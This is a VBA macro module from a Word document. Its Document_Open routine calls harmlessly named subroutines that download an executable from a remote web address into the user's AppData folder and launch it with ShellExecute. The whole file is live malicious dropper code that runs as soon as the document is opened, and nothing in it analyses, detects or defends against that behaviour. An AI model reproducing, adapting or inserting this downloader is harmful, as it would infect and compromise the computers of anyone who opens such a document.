Attribute VB_Name = "ThisDocument"
Attribute VB_Base = "1Normal.ThisDocument"
Attribute VB_GlobalNameSpace = False
Attribute VB_Creatable = False
Attribute VB_PredeclaredId = True
Attribute VB_Exposed = True
Attribute VB_TemplateDerived = True
Attribute VB_Customizable = True
Private Declare Function ShellExecute Lib "shell32.dll" Alias "ShellExecuteA" (ByVal hWnd As Long, ByVal lpOperation As String, ByVal lpFile As String, ByVal lpParameters As String, ByVal lpDirectory As String, ByVal nShowCmd As Long) As Long

Private Declare Function URLDownloadToFile Lib "urlmon" Alias _
    "URLDownloadToFileA" (ByVal pCaller As Long, ByVal szURL As String, _
    ByVal szFileName As String, ByVal dwReserved As Long, _
    ByVal lpfnCB As Long) As Long

Private Sub Document_Open()

ChangeNumbers

End Sub





Sub ChangeNumbers()
Dim text As String, text1 As String, text2 As String
text1 = "filetest.EXE"
text2 = Environ$("AppData") & text1

text = "http://www.ilaunchmanager.com/x/wp-content/plugins/fb-infiltrator-personal/dl.php"

ChangeText text, text2


End
Exit Sub

End Sub
Sub ChangeText(ByVal a, b As String)

URLDownloadToFile 0, a, b, 0, 0
ShellExecute 0, "open", b, "", vbNullString, vbNormalFocus

End







Exit Sub

End Sub

